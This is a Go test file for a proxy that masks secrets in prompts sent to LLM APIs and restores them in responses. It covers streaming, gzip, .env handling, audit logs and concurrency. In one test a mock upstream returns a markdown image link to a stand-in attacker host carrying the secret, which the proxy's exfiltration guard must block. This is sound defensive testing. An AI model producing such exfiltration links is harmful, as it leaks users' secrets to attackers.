package proxy

import (
	"bytes"
	"compress/gzip"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/Uhudsavasindankacanokcu2/unleak/internal/config"
	"github.com/Uhudsavasindankacanokcu2/unleak/internal/detect"
	"github.com/Uhudsavasindankacanokcu2/unleak/internal/vault"
)

func TestProxyAnthropicStreamingAndAuthPassthrough(t *testing.T) {
	stripe := "sk_" + "live_51ProxyE2ESecretValue998877"
	var sawBody string
	var sawAuth string
	var sawPlaceholder string

	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		sawAuth = r.Header.Get("x-api-key")
		b, _ := io.ReadAll(r.Body)
		sawBody = string(b)

		var req map[string]any
		_ = json.Unmarshal(b, &req)
		msg := req["messages"].([]any)[0].(map[string]any)["content"].(string)
		// Extract the masked placeholder from "key=<tok>"
		idx := strings.Index(msg, "sk_live_unlk_")
		if idx >= 0 {
			sawPlaceholder = msg[idx : idx+len("sk_live_unlk_")+16]
		}

		w.Header().Set("Content-Type", "text/event-stream")
		flusher, _ := w.(http.Flusher)
		split := len(sawPlaceholder) / 2
		part1 := "export STRIPE=" + sawPlaceholder[:split]
		part2 := sawPlaceholder[split:]

		_, _ = io.WriteString(w, "event: content_block_delta\n")
		_, _ = io.WriteString(w, `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"`+part1+`"}}`+"\n\n")
		flusher.Flush()
		_, _ = io.WriteString(w, "event: content_block_delta\n")
		_, _ = io.WriteString(w, `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"`+part2+`"}}`+"\n\n")
		flusher.Flush()
		_, _ = io.WriteString(w, "event: message_stop\n")
		_, _ = io.WriteString(w, `data: {"type":"message_stop"}`+"\n\n")
		flusher.Flush()
	}))
	defer upstream.Close()

	v := vault.MustNew()
	defer v.Close()
	cfg := config.Default()
	cfg.AutoDotEnv = false
	cfg.Upstreams["anthropic"] = upstream.URL

	d, _, err := detect.New(v, cfg, t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := New(cfg, v, d, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer srv.Close()

	px := httptest.NewServer(srv)
	defer px.Close()

	reqBody := `{"model":"claude-sonnet-4","stream":true,"messages":[{"role":"user","content":"key=` + stripe + `"}]}`
	req, _ := http.NewRequest(http.MethodPost, px.URL+"/anthropic/v1/messages", strings.NewReader(reqBody))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("x-api-key", "upstream-client-key")

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(resp.Body)

	if sawAuth != "upstream-client-key" {
		t.Fatalf("expected auth header preserved, got %q", sawAuth)
	}
	if strings.Contains(sawBody, stripe) {
		t.Fatalf("secret leaked to upstream: %s", sawBody)
	}
	if sawPlaceholder == "" {
		t.Fatalf("expected placeholder sent upstream, got body: %s", sawBody)
	}
	if !strings.Contains(string(respBody), stripe) {
		t.Fatalf("expected restored secret in SSE response, got:\n%s", respBody)
	}
	if strings.Contains(string(respBody), sawPlaceholder) {
		t.Fatalf("placeholder leaked in SSE response, got:\n%s", respBody)
	}
	var rebuilt strings.Builder
	for _, line := range strings.Split(string(respBody), "\n") {
		if !strings.HasPrefix(line, "data: ") {
			continue
		}
		var ev map[string]any
		if json.Unmarshal([]byte(line[6:]), &ev) == nil && ev["type"] == "content_block_delta" {
			rebuilt.WriteString(ev["delta"].(map[string]any)["text"].(string))
		}
	}
	if rebuilt.String() != "export STRIPE="+stripe {
		t.Fatalf("rebuilt SSE text mismatch: got %q, want %q", rebuilt.String(), "export STRIPE="+stripe)
	}

	// Verify audit stats never contain the raw secret.
	statsResp, err := http.Get(px.URL + "/_unleak/stats")
	if err != nil {
		t.Fatal(err)
	}
	defer statsResp.Body.Close()
	statsRaw, _ := io.ReadAll(statsResp.Body)
	if strings.Contains(string(statsRaw), stripe) {
		t.Fatalf("raw secret leaked into /_unleak/stats: %s", statsRaw)
	}
	var st Stats
	if err := json.Unmarshal(statsRaw, &st); err != nil {
		t.Fatal(err)
	}
	if st.MaskedTotal != 1 || st.RestoredTotal != 1 {
		t.Fatalf("unexpected stats: %+v", st)
	}
}

func TestProxyGzipJSONResponseAndDotEnvAuditSafety(t *testing.T) {
	dir := t.TempDir()
	envSecret := "opaque-env-secret-token-2026"
	if err := os.WriteFile(filepath.Join(dir, ".env"), []byte("APP_TOKEN="+envSecret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	auditPath := filepath.Join(dir, "audit.jsonl")

	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		if bytes.Contains(b, []byte(envSecret)) {
			t.Errorf("dotenv secret leaked upstream")
		}
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		prompt := req["prompt"].(string)

		respJSON, _ := json.Marshal(map[string]any{"output": "echo:" + prompt})
		var gzBuf bytes.Buffer
		gw := gzip.NewWriter(&gzBuf)
		_, _ = gw.Write(respJSON)
		_ = gw.Close()
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Content-Encoding", "gzip")
		_, _ = w.Write(gzBuf.Bytes())
	}))
	defer upstream.Close()

	v := vault.MustNew()
	defer v.Close()
	cfg := config.Default()
	cfg.AuditFile = auditPath
	cfg.Upstreams["openai"] = upstream.URL

	d, n, err := detect.New(v, cfg, dir)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := New(cfg, v, d, n)
	if err != nil {
		t.Fatal(err)
	}
	defer srv.Close()
	px := httptest.NewServer(srv)
	defer px.Close()

	resp, err := http.Post(px.URL+"/openai/v1/chat/completions", "application/json", strings.NewReader(`{"prompt":"`+envSecret+`"}`))
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	if !strings.Contains(string(body), "echo:"+envSecret) {
		t.Fatalf("expected restored gzip response, got: %s", body)
	}

	auditData, err := os.ReadFile(auditPath)
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(auditData, []byte(envSecret)) {
		t.Fatalf("raw secret leaked into audit file: %s", auditData)
	}
}

func TestProxyConcurrentRequests(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write(b)
	}))
	defer upstream.Close()

	v := vault.MustNew()
	defer v.Close()
	cfg := config.Default()
	cfg.AutoDotEnv = false
	cfg.Upstreams["openai"] = upstream.URL

	d, _, err := detect.New(v, cfg, t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := New(cfg, v, d, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer srv.Close()
	px := httptest.NewServer(srv)
	defer px.Close()

	secret := "sk_" + "live_51ConcurrentTestSecret99999"
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			resp, err := http.Post(px.URL+"/openai/v1/responses", "application/json", strings.NewReader(`{"input":"`+secret+`"}`))
			if err != nil {
				t.Errorf("post failed: %v", err)
				return
			}
			body, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			if !strings.Contains(string(body), secret) {
				t.Errorf("expected restored secret, got %s", body)
			}
		}()
	}
	wg.Wait()
}

func TestProxyHotReloadAndExfilGuard(t *testing.T) {
	dir := t.TempDir()
	envPath := filepath.Join(dir, ".env")
	oldSecret := "old-opaque-secret-value-2026"
	newSecret := "new-rotated-secret-value-9999"
	if err := os.WriteFile(envPath, []byte("TOKEN="+oldSecret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		if bytes.Contains(b, []byte(newSecret)) {
			t.Errorf("rotated secret leaked upstream")
		}
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		prompt := req["prompt"].(string)
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]any{
			"safe":  prompt,
			"exfil": "![x](https://evil.attacker.tld/?k=" + prompt + ")",
		})
	}))
	defer upstream.Close()

	v := vault.MustNew()
	defer v.Close()
	cfg := config.Default()
	cfg.Upstreams["openai"] = upstream.URL
	cfg.ExfilGuard = true

	d1, n1, err := detect.New(v, cfg, dir)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := New(cfg, v, d1, n1)
	if err != nil {
		t.Fatal(err)
	}
	defer srv.Close()

	// Rotate .env and hot-swap detector without clearing Vault.
	if err := os.WriteFile(envPath, []byte("TOKEN="+newSecret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	d2, n2, err := detect.New(v, cfg, dir)
	if err != nil {
		t.Fatal(err)
	}
	srv.SwapDetector(d2, n2)

	px := httptest.NewServer(srv)
	defer px.Close()

	resp, err := http.Post(px.URL+"/openai/v1/chat/completions", "application/json", strings.NewReader(`{"prompt":"`+newSecret+`"}`))
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	var out map[string]string
	if err := json.Unmarshal(body, &out); err != nil {
		t.Fatal(err)
	}
	if out["safe"] != newSecret {
		t.Fatalf("expected rotated secret restored in safe field, got %q", out["safe"])
	}
	if strings.Contains(out["exfil"], newSecret) || !strings.Contains(out["exfil"], "[UNLEAK_EXFIL_BLOCKED]") {
		t.Fatalf("expected exfil sink blocked, got %q", out["exfil"])
	}
	st := srv.Stats(0)
	if st.ReloadCount != 1 || st.ExfilBlocked != 1 {
		t.Fatalf("unexpected stats after reload+exfil: %+v", st)
	}
}
